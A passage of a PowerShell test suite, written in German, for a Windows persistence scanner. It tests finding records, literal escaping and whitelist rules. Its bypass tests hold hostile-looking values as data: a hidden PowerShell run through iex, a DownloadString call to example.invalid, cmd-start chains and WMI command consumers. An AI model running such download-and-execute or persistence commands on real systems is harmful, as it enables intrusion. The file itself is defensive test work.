Register-WaechterTest -Gruppe 'Common' -Name 'Fund: Pflichtfelder, Id-Format, Protokollfelder' -Skript {
    $f = New-WaechterFund -Modul Persistenz -Kategorie 'Autostart' -Schwere Hoch -Titel 'Testtitel' -Beschreibung 'Testbeschreibung' `
        -Ort 'HKCU:\Software\WaechterTest\Run' -Name 'TestWert' -Wert 'C:\Temp\x.exe' -Indikatoren @('a', 'b', 'a')
    Assert-WaechterFund $f 'Persistenz'
    Assert-WaechterWahr ($f.Id -cmatch '^PERS-[0-9a-f]{16}$') ('Praefix PERS + 16 Hex: ' + $f.Id)
    foreach ($feld in @('Id', 'Modul', 'Kategorie', 'Schwere', 'Titel', 'Beschreibung', 'Ort', 'Wert', 'Empfehlung', 'Zeile', 'Indikatoren', 'Aktion', 'Zeit')) {
        Assert-WaechterWahr ($null -ne $f.PSObject.Properties[$feld]) ('Feld ' + $feld)
    }
    Assert-WaechterGleich 2 @($f.Indikatoren).Count 'Indikatoren ohne Doppelte'
    Assert-WaechterGleich 'Keine' $f.Aktion.Typ 'Standardaktion'
    Assert-WaechterGleich 3 $f.SchwereRang 'SchwereRang Hoch'
    $praefixe = @{ System = 'SYS-'; Projekte = 'PROJ-'; Engine = 'ENG-' }
    foreach ($m in $praefixe.Keys) {
        $g = New-WaechterFund -Modul $m -Kategorie 'K' -Schwere Info -Titel 'T' -Beschreibung 'B' -Ort 'O'
        Assert-WaechterWahr ($g.Id.StartsWith($praefixe[$m])) ('Praefix fuer ' + $m)
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Fund: Id stabil, abhaengig von Ort/Name/Zeile/Wert' -Skript {
    $a = New-WaechterFund -Modul System -Kategorie 'K' -Schwere Mittel -Titel 'T1' -Beschreibung 'B' -Ort 'C:\A\b.exe' -Wert 'w'
    $b = New-WaechterFund -Modul System -Kategorie 'K' -Schwere Hoch -Titel 'T2' -Beschreibung 'anders' -Ort 'c:\a\B.EXE' -Wert 'w'
    Assert-WaechterGleich $a.Id $b.Id 'gleiche Id trotz anderer Schwere/Titel und Gross/Klein im Ort'
    $c = New-WaechterFund -Modul System -Kategorie 'K' -Schwere Mittel -Titel 'T' -Beschreibung 'B' -Ort 'C:\A\b.exe' -Wert 'w2'
    $d = New-WaechterFund -Modul System -Kategorie 'K' -Schwere Mittel -Titel 'T' -Beschreibung 'B' -Ort 'C:\A\b.exe' -Wert 'w' -Zeile 5
    $e = New-WaechterFund -Modul System -Kategorie 'K' -Schwere Mittel -Titel 'T' -Beschreibung 'B' -Ort 'C:\A\b.exe' -Wert 'w' -Name 'n'
    Assert-WaechterWahr ($a.Id -ne $c.Id) 'anderer Wert -> andere Id'
    Assert-WaechterWahr ($a.Id -ne $d.Id) 'andere Zeile -> andere Id'
    Assert-WaechterWahr ($a.Id -ne $e.Id) 'anderer Name -> andere Id'
    Assert-WaechterGleich 5 $d.Zeile 'Zeile uebernommen'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Fund: Id-Kollision mit anderem Inhalt bekommt Suffix' -Skript {
    $daten = Join-Path (Get-WaechterPfad -Art Fixtures) 'nicht-angelegt'
    $parameter = @{ Modul = 'Persistenz'; Kategorie = 'Autostart-Registry'; Schwere = 'Mittel'; Titel = 'T'; Beschreibung = 'B'
                    Ort = 'HKCU:\Software\WaechterTest\Run'; Name = 'Kollision'; Wert = 'Write-Output test' }
    $null = New-WaechterKontext -Modus Scan -DatenOrdner $daten -KeineFragen
    $basis = (New-WaechterFund @parameter).Id
    Assert-WaechterWahr ($basis -cmatch '^PERS-[0-9a-f]{16}$') ('16 Hex-Zeichen: ' + $basis)
    $null = New-WaechterKontext -Modus Scan -DatenOrdner $daten -KeineFragen
    $script:WaechterIdMaterial[$basis] = Get-WaechterHash 'anderes Material 1'
    $script:WaechterIdMaterial[$basis + '-2'] = Get-WaechterHash 'anderes Material 2'
    $f = New-WaechterFund @parameter
    Assert-WaechterGleich ($basis + '-3') $f.Id 'naechste freie Nummer'
    Assert-WaechterFund $f 'Persistenz'
    Assert-WaechterWahr ($f.Id -cmatch '^[A-Za-z0-9-]{1,80}$') 'Zeichensatz der GUI'
    Assert-WaechterGleich $f.Id (New-WaechterFund @parameter).Id 'derselbe Fund behaelt im Lauf seine Id'
    $null = New-WaechterKontext -Modus Scan -DatenOrdner $daten -KeineFragen
    Assert-WaechterGleich $basis (New-WaechterFund @parameter).Id 'neuer Kontext = neuer Lauf, wieder die Basis-Id'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Fund: Wert bis 1.048.576 Zeichen voll, darueber gekuerzt mit Gesamtlaenge' -Skript {
    $grenze = $script:WaechterMaxWertLaenge
    Assert-WaechterGleich 1048576 $grenze 'Grenze fuer Fund.Wert'
    $f = New-WaechterFund -Modul Projekte -Kategorie 'K' -Schwere Info -Titel 'T' -Beschreibung 'B' -Ort 'C:\x.txt' -Wert ('A' * 5000)
    Assert-WaechterGleich 5000 $f.Wert.Length '5000 Zeichen bleiben voll'
    Assert-WaechterWahr ($null -eq $f.PSObject.Properties['Gekuerzt'] -and $null -eq $f.PSObject.Properties['WertLaenge']) 'voller Wert ohne Gekuerzt/WertLaenge'
    $g = New-WaechterFund -Modul Projekte -Kategorie 'K' -Schwere Info -Titel 'T' -Beschreibung 'B' -Ort 'C:\y.txt' -Wert ('B' * $grenze)
    Assert-WaechterGleich $grenze $g.Wert.Length 'genau an der Grenze voll'
    Assert-WaechterWahr ($null -eq $g.PSObject.Properties['Gekuerzt']) 'an der Grenze nicht gekuerzt'
    $h = New-WaechterFund -Modul Projekte -Kategorie 'K' -Schwere Info -Titel 'T' -Beschreibung 'B' -Ort 'C:\z.txt' -Wert ('C' * ($grenze + 1))
    Assert-WaechterFund $h 'Projekte'
    Assert-WaechterWahr ($h.Gekuerzt -eq $true) 'Gekuerzt = true'
    Assert-WaechterGleich ($grenze + 1) $h.WertLaenge 'Gesamtlaenge vermerkt'
    Assert-WaechterWahr ($h.Wert.Length -le ($grenze + 60) -and $h.Wert.StartsWith(('C' * 1000), [System.StringComparison]::Ordinal)) 'gekuerzt auf die Grenze'
    Assert-WaechterWahr ($h.Wert.EndsWith('[gekuerzt, 1048577 Zeichen gesamt]', [System.StringComparison]::Ordinal)) 'Hinweis auf Originallaenge'
    $ev = ConvertTo-WaechterFundEreignis -Fund $h
    Assert-WaechterWahr ($ev.Gekuerzt -eq $true -and $ev.Wert.Length -lt 9000) 'Ereignis gekappt und gekuerzt'
    Assert-WaechterGleich ($grenze + 1) $ev.WertLaenge 'Ereignis traegt die Gesamtlaenge weiter'
    $unsichtbar = 'abc' + [string][char]0x200B + 'def' + [string][char]0x202E
    $k = Get-WaechterKurztext $unsichtbar
    Assert-WaechterGleichExakt ('abc<U+200B>def<U+202E>') $k 'unsichtbare Zeichen sichtbar gemacht'
    Assert-WaechterGleich 400 $script:WaechterKurzAnzeigeLaenge 'eigene Konstante fuer kurze Anzeigen'
    $kurz = Get-WaechterKurzform -Text ('D' * 1000) -Max $script:WaechterKurzAnzeigeLaenge
    Assert-WaechterWahr ($kurz.Gekuerzt -and $kurz.Laenge -eq 1000 -and $kurz.Text.Length -lt 450) 'Kurzform mit -Max 400'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Befehl-Literal: Anfuehrungszeichen verdoppelt, Steuer-/Bidi-Zeichen ergeben nur Text' -Skript {
    Assert-WaechterGleichExakt "'C:\Temp\a b.txt'" (ConvertTo-WaechterPsLiteral 'C:\Temp\a b.txt') 'einfacher Pfad'
    Assert-WaechterGleichExakt "''" (ConvertTo-WaechterPsLiteral '') 'leerer Text'
    Assert-WaechterWahr ($null -eq (ConvertTo-WaechterPsLiteral $null)) '$null bleibt $null'
    Assert-WaechterGleichExakt "'it''s'" (ConvertTo-WaechterPsLiteral "it's") 'Apostroph verdoppelt'
    $rq = [string][char]0x2019
    Assert-WaechterGleichExakt ("'a" + $rq + $rq + "b'") (ConvertTo-WaechterPsLiteral ('a' + $rq + 'b')) 'U+2019 verdoppelt'
    Assert-WaechterGleichExakt "'`$(Write-Output test); x'" (ConvertTo-WaechterPsLiteral '$(Write-Output test); x') 'keine Auswertung in einfachen Anfuehrungszeichen'
    $faelle = [ordered]@{ 'TAB' = 0x09; 'BS' = 0x08; 'ESC' = 0x1B; 'DEL' = 0x7F; 'U+0085' = 0x85; 'U+202E' = 0x202E
                          'NUL' = 0x00; 'CR' = 0x0D; 'LF' = 0x0A; 'U+009F' = 0x9F; 'U+2028' = 0x2028; 'U+2029' = 0x2029
                          'U+061C' = 0x061C; 'U+200E' = 0x200E; 'U+200F' = 0x200F; 'U+202A' = 0x202A; 'U+2066' = 0x2066; 'U+2069' = 0x2069 }
    foreach ($n in $faelle.Keys) {
        $text = "C:\Temp\a'" + [string][char]$faelle[$n] + 'b.txt'
        Assert-WaechterWahr ($null -eq (ConvertTo-WaechterPsLiteral $text)) ('kein Befehl bei ' + $n)
    }
    $shy = 'ab' + [string][char]0xAD + 'c'
    Assert-WaechterGleichExakt ("'" + $shy + "'") (ConvertTo-WaechterPsLiteral $shy) 'U+00AD ergibt weiter ein Literal'
    Assert-WaechterGleichExakt 'U+00AD' ((Get-WaechterUnsichtbar -Text $shy).Codes -join ',') 'U+00AD bleibt fuer den Aufrufer erkennbar'
    foreach ($code in @(0x20, 0x7E, 0xA0, 0x2027, 0x202F, 0x2065, 0x206A)) {
        $t = 'x' + [string][char]$code + 'y'
        Assert-WaechterGleichExakt ("'" + $t + "'") (ConvertTo-WaechterPsLiteral $t) ('Literal bei U+' + $code.ToString('X4'))
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Fund: ungueltige Schwere/Modul/Aktion werfen Fehler' -Skript {
    Assert-WaechterFehler { New-WaechterFund -Modul System -Kategorie 'K' -Schwere 'Sehr hoch' -Titel 'T' -Beschreibung 'B' -Ort 'O' } 'Schwere'
    Assert-WaechterFehler { New-WaechterFund -Modul 'Unbekannt' -Kategorie 'K' -Schwere Info -Titel 'T' -Beschreibung 'B' -Ort 'O' } 'Modul'
    Assert-WaechterFehler { New-WaechterFund -Modul System -Kategorie 'K' -Schwere Info -Titel 'T' -Beschreibung 'B' -Ort 'O' -Aktion @{ Typ = 'Datei' } } 'Aktion ohne Pfad'
    Assert-WaechterFehler { New-WaechterFund -Modul System -Kategorie 'K' -Schwere Info -Titel 'T' -Beschreibung 'B' -Ort 'O' -Aktion @{ Typ = 'Loeschen'; Pfad = 'x' } } 'unbekannter Typ'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Fund: Engine-Funde werden nie als bekannt/legitim markiert' -Skript {
    $basis = Get-WaechterPfad -Art Basis
    $eigen = Join-Path $basis 'lib\Common.ps1'
    $p = New-WaechterFund -Modul Projekte -Kategorie 'Skriptdatei' -Schwere Hoch -Titel 'T' -Beschreibung 'B' -Ort $eigen
    Assert-WaechterGleich 'waechter-selbst' $p.Whitelist 'eigene Datei in einem Scan-Modul'
    Assert-WaechterGleich 'Info' $p.Schwere 'gedeckelt'
    $e = New-WaechterFund -Modul Engine -Kategorie 'Engine-Fehler' -Schwere Hoch -Titel 'T' -Beschreibung 'B' -Ort $eigen -Wert 'Ladefehler'
    Assert-WaechterGleich $null $e.Whitelist 'Engine-Fehler ohne Whitelist'
    Assert-WaechterGleich 'Hoch' $e.Schwere 'Engine-Fehler behaelt Schwere'
    $aufruf = 'powershell.exe -NoProfile -ExecutionPolicy Bypass -File "' + (Join-Path $basis 'Waechter.ps1') + '" -Modus Scan -Ausgabe JsonStream'
    $s = New-WaechterFund -Modul System -Kategorie 'Prozess' -Schwere Mittel -Titel 'T' -Beschreibung 'B' -Ort 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' -Wert $aufruf
    Assert-WaechterGleich 'waechter-selbst-aufruf' $s.Whitelist 'Engine-Aufruf im Prozess-Modul'
    $u = New-WaechterFund -Modul Engine -Kategorie 'Engine-Umgebung' -Schwere Kritisch -Titel 'T' -Beschreibung 'B' -Ort 'Engine:Prozessumgebung' -Wert $aufruf
    Assert-WaechterGleich $null $u.Whitelist 'Engine-Umgebung ohne Whitelist'
    Assert-WaechterGleich 'Kritisch' $u.Schwere 'Engine-Umgebung behaelt Schwere'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Aktion: alle Typen gueltig, Pflichtfelder geprueft' -Skript {
    $details = @{ DateiHash = ('0' * 64); Zeile = 3; Ausschnitt = '<PostBuildEvent>echo test</PostBuildEvent>'; XPath = "//*[local-name()='PostBuildEvent']" }
    $aktionen = @(
        (New-WaechterAktion -Typ Keine),
        (New-WaechterAktion -Typ RegistryWert -Schluessel 'HKCU:\Software\WaechterTest' -Name 'Wert1'),
        (New-WaechterAktion -Typ RegistryWert -Schluessel 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' -Name 'Shell' -Sollwert 'explorer.exe'),
        (New-WaechterAktion -Typ RegistryWert -Schluessel 'HKCU:\Software\WaechterTest' -Name ''),
        (New-WaechterAktion -Typ RegistrySchluessel -Schluessel 'HKCU:\Software\WaechterTest\Sub'),
        (New-WaechterAktion -Typ Datei -Pfad 'C:\Temp\x.exe'),
        (New-WaechterAktion -Typ GeplanteAufgabe -Pfad '\' -Name 'Aufgabe'),
        (New-WaechterAktion -Typ Dienst -Name 'Dienst1'),
        (New-WaechterAktion -Typ DateiBereinigen -Pfad 'C:\p\x.vcxproj' -Methode XmlElement -Details $details)
    )
    foreach ($a in $aktionen) { Assert-WaechterGleich $null (Test-WaechterAktion $a) ('gueltig: ' + $a.Typ) }
    Assert-WaechterGleich 'explorer.exe' $aktionen[2].Sollwert 'Sollwert'
    Assert-WaechterFehler { New-WaechterAktion -Typ RegistryWert -Schluessel 'Software\X' -Name 'a' } 'Registry ohne Hive'
    Assert-WaechterFehler { New-WaechterAktion -Typ GeplanteAufgabe -Pfad 'Microsoft' -Name 'a' } 'Aufgabenpfad ohne Backslash'
    Assert-WaechterFehler { New-WaechterAktion -Typ DateiBereinigen -Pfad 'C:\x.json' -Methode JsonSchluessel -Details @{ DateiHash = 'x'; Zeile = 1; Ausschnitt = 'a' } } 'JsonPfad fehlt'
    Assert-WaechterFehler { New-WaechterAktion -Typ DateiBereinigen -Pfad 'C:\x.txt' -Methode Zeilen -Details @{ Zeile = 1; Ausschnitt = 'a'; Zeilen = @(1) } } 'DateiHash fehlt'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Aktion: JSON-Rundreise ergibt wieder Hashtables' -Skript {
    $details = @{ DateiHash = ('a' * 64); Zeile = 7; Ausschnitt = 'x'; Zeilen = @(7, 8); Modus = 'ZeilenEntfernen' }
    $f = New-WaechterFund -Modul Projekte -Kategorie 'K' -Schwere Mittel -Titel 'T' -Beschreibung 'B' -Ort 'C:\p\a.ps1' -Zeile 7 `
        -Aktion (New-WaechterAktion -Typ DateiBereinigen -Pfad 'C:\p\a.ps1' -Methode Zeilen -Details $details)
    $zurueck = ConvertFrom-Json (ConvertTo-Json -InputObject $f -Depth 12)
    $h = ConvertTo-WaechterHashtable $zurueck.Aktion
    Assert-WaechterWahr ($h -is [hashtable]) 'Aktion ist Hashtable'
    Assert-WaechterWahr ($h.Details -is [hashtable]) 'Details ist Hashtable'
    Assert-WaechterGleich 2 @($h.Details.Zeilen).Count 'Zeilen-Array erhalten'
    Assert-WaechterGleich $null (Test-WaechterAktion $zurueck.Aktion) 'nach JSON weiterhin gueltig'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Whitelist: Notepad++-RunOnce nur mit exaktem Befehl' -Skript {
    $runOnce = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce'
    $optionen = Join-WaechterTestText @(' -NoProfile -NonInteractive -Window', 'Style Hid', 'den -Execution', 'Policy By', 'pass')
    $echt1 = 'powershell' + $optionen + ' -Command "Add-AppxPackage -Path ''C:\Program Files\Notepad++\contextMenu\NppShell.msix'' -ExternalLocation ''C:\Program Files\Notepad++\contextMenu\''"'
    $echt2 = '"C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe"' + $optionen + ' -Command "$p = (Get-ItemProperty -LiteralPath ''HKLM:\SOFTWARE\Notepad++'' -Name ContextMenuFolder).ContextMenuFolder.TrimEnd(''\''); Add-AppxPackage -Path (Join-Path $p ''NppShell.msix'') -ExternalLocation $p; Remove-ItemProperty -LiteralPath ''HKLM:\SOFTWARE\Notepad++'' -Name ContextMenuFolder -ErrorAction SilentlyContinue"'
    foreach ($fall in @(@{ Ort = $runOnce; Wert = $echt1 }, @{ Ort = 'HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce'; Wert = $echt1 }, @{ Ort = $runOnce; Wert = $echt2 })) {
        $f = New-WaechterFund -Modul Persistenz -Kategorie 'Autostart-Registry' -Schwere Hoch -Titel 'T' -Beschreibung 'B' -Ort $fall.Ort -Name 'RegisterNppShell' -Wert $fall.Wert `
            -Aktion (New-WaechterAktion -Typ RegistryWert -Schluessel $runOnce -Name 'RegisterNppShell')
        Assert-WaechterGleich 'npp-shell' $f.Whitelist ('Regel-Id fuer ' + $fall.Ort)
        Assert-WaechterGleich 'Info' $f.Schwere 'Whitelist deckelt auf Info'
        Assert-WaechterGleich 'Keine' $f.Aktion.Typ 'legitime Eintraege bekommen keine Aktion'
        Assert-WaechterWahr ($f.Beschreibung -match 'Bekannt legitim') 'Hinweis in der Beschreibung'
    }
    $ausfuehren = Join-WaechterTestText @('i', 'ex')
    $versteckt = Join-WaechterTestText @('-w', ' hid', 'den')
    $ziel = 'C:\Users\Public\example.exe'
    $faelle = @(
        @{ Fall = 'anderer Name'; Ort = $runOnce; Name = 'Updater'; Wert = $echt1 }
        @{ Fall = 'Run statt RunOnce'; Ort = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'; Name = 'RegisterNppShell'; Wert = $echt1 }
        @{ Fall = 'Marker als Kommentar'; Ort = $runOnce; Name = 'RegisterNppShell'; Wert = ('powershell ' + $versteckt + ' -c "Write-Output test | ' + $ausfuehren + '" # Add-AppxPackage NppShell.msix') }
        @{ Fall = 'cmd start + rem'; Ort = $runOnce; Name = 'RegisterNppShell'; Wert = ('cmd /c start "" ' + $ziel + ' & rem Add-AppxPackage NppShell.msix') }
        @{ Fall = 'echter Befehl + Anhang'; Ort = $runOnce; Name = 'RegisterNppShell'; Wert = ($echt2 + (Join-WaechterTestText @('; (New-Object Net.Web', 'Client).Download', 'String(''http://example.invalid/x'')'))) }
        @{ Fall = 'Paket aus fremdem Ordner'; Ort = $runOnce; Name = 'RegisterNppShell'; Wert = $echt1.Replace('C:\Program Files\Notepad++', 'C:\Users\Public\Notepad++') }
        @{ Fall = 'Zeilenumbruch + zweiter Befehl'; Ort = $runOnce; Name = 'RegisterNppShell'; Wert = ($echt1 + "`n" + 'Write-Output test') }
    )
    foreach ($fall in $faelle) {
        $g = New-WaechterFund -Modul Persistenz -Kategorie 'Autostart-Registry' -Schwere Hoch -Titel 'T' -Beschreibung 'B' -Ort $fall.Ort -Name $fall.Name -Wert $fall.Wert
        Assert-WaechterGleich $null $g.Whitelist ('keine Whitelist: ' + $fall.Fall)
        Assert-WaechterGleich 'Hoch' $g.Schwere ('Schwere bleibt: ' + $fall.Fall)
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Whitelist: WMI, Aufgaben, Claude und Engine-Aufruf nicht umgehbar' -Skript {
    $basis = Get-WaechterPfad -Art Basis
    $ziel = 'C:\Users\Public\example.exe'
    $psPfad = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
    $claudeShell = $psPfad + ' ' + $script:WaechterWlClaudeSkript
    $engine = Join-Path $basis 'Waechter.ps1'
    $faelle = @(
        @{ Fall = 'WMI-Filter'; Erwartet = 'wmi-scm-eventlog-filter'; Modul = 'Persistenz'; Kategorie = 'WMI-Abonnement'; Ort = 'WMI:root\subscription\__EventFilter\SCM Event Log Filter'; Name = 'SCM Event Log Filter'; Wert = 'select * from MSFT_SCMEventLogEvent' }
        @{ Fall = 'WMI-Empfaenger'; Erwartet = 'wmi-scm-eventlog-consumer'; Modul = 'Persistenz'; Kategorie = 'WMI-Abonnement'; Ort = 'WMI:root\subscription\NTEventLogEventConsumer\SCM Event Log Consumer'; Name = 'SCM Event Log Consumer'; Wert = 'Service Control Manager' }
        @{ Fall = 'WMI-Verknuepfung'; Erwartet = 'wmi-scm-eventlog-binding'; Modul = 'Persistenz'; Kategorie = 'WMI-Abonnement'; Ort = 'WMI:root\subscription\__FilterToConsumerBinding\SCM Event Log Consumer'; Name = 'SCM Event Log Consumer'; Wert = '__EventFilter.Name="SCM Event Log Filter" -> NTEventLogEventConsumer.Name="SCM Event Log Consumer"' }
        @{ Fall = 'NetTrace-Aufgabe'; Erwartet = 'nettrace-gathernetworkinfo'; Modul = 'Persistenz'; Kategorie = 'Geplante Aufgabe'; Ort = '\Microsoft\Windows\NetTrace\GatherNetworkInfo'; Name = 'GatherNetworkInfo'; Wert = '%windir%\system32\gatherNetworkInfo.vbs' }
        @{ Fall = 'Engine-Aufruf'; Erwartet = 'waechter-selbst-aufruf'; Modul = 'Persistenz'; Kategorie = 'Autostart-Registry'; Ort = 'HKCU:\Software\WaechterTest\Run'; Name = 'Waechter'; Wert = ('powershell.exe -NoProfile -File "' + $engine + '" -Modus Status') }
        @{ Fall = 'B: CommandLine-Consumer mit Standardnamen'; Erwartet = $null; Modul = 'Persistenz'; Kategorie = 'WMI'; Ort = 'root\subscription:CommandLineEventConsumer'; Name = 'SCM Event Log Consumer'; Wert = ('cmd.exe /c ' + $ziel) }
        @{ Fall = 'B2: CommandLine-Consumer im WMI-Format'; Erwartet = $null; Modul = 'Persistenz'; Kategorie = 'WMI-Abonnement'; Ort = 'WMI:root\subscription\CommandLineEventConsumer\SCM Event Log Consumer'; Name = 'SCM Event Log Consumer'; Wert = ('cmd.exe /c ' + $ziel) }
        @{ Fall = 'B3: Ereignisprotokoll-Empfaenger mit URL'; Erwartet = $null; Modul = 'Persistenz'; Kategorie = 'WMI-Abonnement'; Ort = 'WMI:root\subscription\NTEventLogEventConsumer\SCM Event Log Consumer'; Name = 'SCM Event Log Consumer'; Wert = 'http://example.invalid/x' }
        @{ Fall = 'B4: Filter mit anderer Abfrage'; Erwartet = $null; Modul = 'Persistenz'; Kategorie = 'WMI-Abonnement'; Ort = 'WMI:root\subscription\__EventFilter\SCM Event Log Filter'; Name = 'SCM Event Log Filter'; Wert = 'select * from __InstanceModificationEvent within 60' }
        @{ Fall = 'C: claude.exe in Public, Signierer nur behauptet'; Erwartet = $null; Modul = 'System'; Kategorie = 'Prozess'; Ort = 'C:\Users\Public\claude.exe'; Name = 'claude.exe'; Wert = 'C:\Users\Public\claude.exe'; Daten = @{ Signierer = 'CN=Not Anthropic Fake'; SignaturStatus = 'NichtVertrauenswuerdig' } }
        @{ Fall = 'C2: bekannter Claude-Ort, Datei fehlt'; Erwartet = $null; Modul = 'System'; Kategorie = 'Prozess'; Ort = 'C:\Program Files\WindowsApps\Claude_0.0.0.1_x64__waechtertest\app\claude.exe'; Name = 'claude.exe'; Wert = 'claude.exe'; Daten = @{ Signierer = 'CN="Anthropic, PBC"'; SignaturStatus = 'Gueltig' } }
        @{ Fall = 'C3: Claude-Shell, nur Vorfahren-Text'; Erwartet = $null; Modul = 'System'; Kategorie = 'Prozess'; Ort = $psPfad; Name = 'powershell.exe'; Wert = $claudeShell; Daten = @{ Vorfahren = 'cmd.exe > claude.exe > claude.exe' } }
        @{ Fall = 'C4: Claude-Shell ohne claude.exe-Vorfahr'; Erwartet = $null; Modul = 'System'; Kategorie = 'Prozess'; Ort = $psPfad; Name = 'powershell.exe'; Wert = $claudeShell; Daten = @{ Pid = 4; Vorfahren = 'claude.exe' } }
        @{ Fall = 'D: Engine-Pfad nur als Anhang'; Erwartet = $null; Modul = 'Persistenz'; Kategorie = 'Autostart-Registry'; Ort = 'HKCU:\Software\WaechterTest\Run'; Name = 'Updater'; Wert = ('cmd /c ' + $ziel + ' & rem ' + $engine) }
        @{ Fall = 'D2: echter Engine-Aufruf + Verkettung'; Erwartet = $null; Modul = 'Persistenz'; Kategorie = 'Autostart-Registry'; Ort = 'HKCU:\Software\WaechterTest\Run'; Name = 'Waechter'; Wert = ('powershell.exe -NoProfile -File "' + $engine + '" -Modus Status & ' + $ziel) }
        @{ Fall = 'D3: fremdes Skript neben der Engine'; Erwartet = $null; Modul = 'Persistenz'; Kategorie = 'Autostart-Registry'; Ort = 'HKCU:\Software\WaechterTest\Run'; Name = 'Waechter'; Wert = ('powershell.exe -NoProfile -File "' + (Join-Path $basis 'tests\fixtures\x\Waechter.ps1') + '"') }
        @{ Fall = 'E: fremde Aktion in MS-Aufgabe'; Erwartet = $null; Modul = 'Persistenz'; Kategorie = 'Geplante Aufgabe'; Ort = '\Microsoft\Windows\NetTrace\GatherNetworkInfo'; Name = 'GatherNetworkInfo'; Wert = ($ziel + ' gatherNetworkInfo.vbs') }
        @{ Fall = 'E2: Skript aus Benutzerordner'; Erwartet = $null; Modul = 'Persistenz'; Kategorie = 'Geplante Aufgabe'; Ort = '\Microsoft\Windows\NetTrace\GatherNetworkInfo'; Name = 'GatherNetworkInfo'; Wert = 'C:\Users\Public\gatherNetworkInfo.vbs' }
    )
    foreach ($fall in $faelle) {
        $daten = $fall.Daten; if ($null -eq $daten) { $daten = @{} }
        $f = New-WaechterFund -Modul $fall.Modul -Kategorie $fall.Kategorie -Schwere Kritisch -Titel 'T' -Beschreibung 'B' -Ort $fall.Ort -Name $fall.Name -Wert $fall.Wert -Daten $daten
        Assert-WaechterGleich $fall.Erwartet $f.Whitelist ('Regel: ' + $fall.Fall)
        if ($null -eq $fall.Erwartet) { Assert-WaechterGleich 'Kritisch' $f.Schwere ('Schwere bleibt: ' + $fall.Fall) }
        else { Assert-WaechterGleich 'Info' $f.Schwere ('gedeckelt: ' + $fall.Fall) }
    }
    Assert-WaechterFalsch (Test-WaechterClaudeVorfahr -Daten @{ Pid = 'abc' }) 'ungueltige Pid'
    Assert-WaechterFalsch (Test-WaechterClaudeVorfahr -Daten $null) 'ohne Daten'
    Assert-WaechterFalsch (Test-WaechterClaudeApp -Pfad 'C:\Users\Public\claude.exe') 'claude.exe an fremdem Ort'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Whitelist: Regel-Mechanik (Verankerung, Vorlagen, Daten, Warnsignale)' -Skript {
    $alt = $script:WaechterWhitelist
    try {
        $script:WaechterWhitelist = @($alt) + @(
            @{ Id = 'test-regel'; MaxSchwere = 'Niedrig'; Module = @('System'); Kategorien = 'Prozess'; Grund = 'Testregel'
               OrtMuster = 'C:\\WaechterTest\\werkzeug\.exe'; WertVorlagen = @('"C:\WaechterTest\werkzeug.exe" --modus {NAME}')
               DatenMuster = @{ Quelle = 'Test' }; AusserIndikatoren = $script:WaechterWlProzessWarnsignale }
        )
        $script:WaechterWlCache = $null
        $basisFall = @{ Modul = 'System'; Kategorie = 'Prozess'; Ort = 'C:\WaechterTest\werkzeug.exe'; Name = 'werkzeug.exe'
                        Wert = '"C:\WaechterTest\werkzeug.exe" --modus test'; Daten = @{ Quelle = 'Test' }; Indikatoren = @('harmlos') }
        $pruefe = {
            param([hashtable]$Aenderung)
            $p = @{}
            foreach ($schl in $basisFall.Keys) { $p[$schl] = $basisFall[$schl] }
            foreach ($schl in $Aenderung.Keys) { $p[$schl] = $Aenderung[$schl] }
            $r = Test-WaechterWhitelist @p
            if ($null -eq $r) { return $null }
            return $r.Id
        }
        Assert-WaechterGleich 'test-regel' (& $pruefe @{}) 'alle Bedingungen erfuellt'
        Assert-WaechterGleich 'test-regel' (& $pruefe @{ Ort = 'c:\waechtertest\WERKZEUG.EXE' }) 'Gross/Klein egal'
        Assert-WaechterGleich 'test-regel' (& $pruefe @{ Wert = (' "C:\WaechterTest\werkzeug.exe"   --modus   test' + "`t") }) 'Leerzeichen/Tabs am Rand, mehrere Leerzeichen'
        $nein = @(
            @{ Ort = 'C:\WaechterTest\werkzeug.exe.bak' }, @{ Ort = 'D:\x\C:\WaechterTest\werkzeug.exe' },
            @{ Wert = '"C:\WaechterTest\werkzeug.exe" --modus test; Write-Output test' }, @{ Wert = ('"C:\WaechterTest\werkzeug.exe" --modus test' + "`n" + 'Write-Output test') },
            @{ Wert = 'x "C:\WaechterTest\werkzeug.exe" --modus test' }, @{ Daten = @{} }, @{ Daten = @{ Quelle = 'Test2' } }, @{ Daten = $null },
            @{ Indikatoren = @('harmlos', 'namensimitation') }, @{ Modul = 'Persistenz' }, @{ Kategorie = 'Dienst' }
        )
        foreach ($aenderung in $nein) {
            $text = (@($aenderung.Keys) -join ',') + '=' + (@($aenderung.Values | ForEach-Object { [string]$_ }) -join ',')
            Assert-WaechterGleich $null (& $pruefe $aenderung) ('darf nicht greifen: ' + $text)
        }
        $f = New-WaechterFund -Modul System -Kategorie 'Prozess' -Schwere Hoch -Titel 'T' -Beschreibung 'B' -Ort 'C:\WaechterTest\werkzeug.exe' -Wert '"C:\WaechterTest\werkzeug.exe" --modus test' `
            -Daten @{ Quelle = 'Test' } -Aktion (New-WaechterAktion -Typ Datei -Pfad 'C:\WaechterTest\werkzeug.exe')
        Assert-WaechterGleich 'test-regel' $f.Whitelist 'Fund: Regel angewendet'
        Assert-WaechterGleich 'Niedrig' $f.Schwere 'auf MaxSchwere gedeckelt'
        Assert-WaechterGleich 'Keine' $f.Aktion.Typ 'Aktion entfernt'
        $g = New-WaechterFund -Modul System -Kategorie 'Prozess' -Schwere Info -Titel 'T' -Beschreibung 'B' -Ort 'C:\WaechterTest\werkzeug.exe' -Wert '"C:\WaechterTest\werkzeug.exe" --modus test' -Daten @{ Quelle = 'Test' }
        Assert-WaechterGleich 'Info' $g.Schwere 'Deckel hebt nie an'
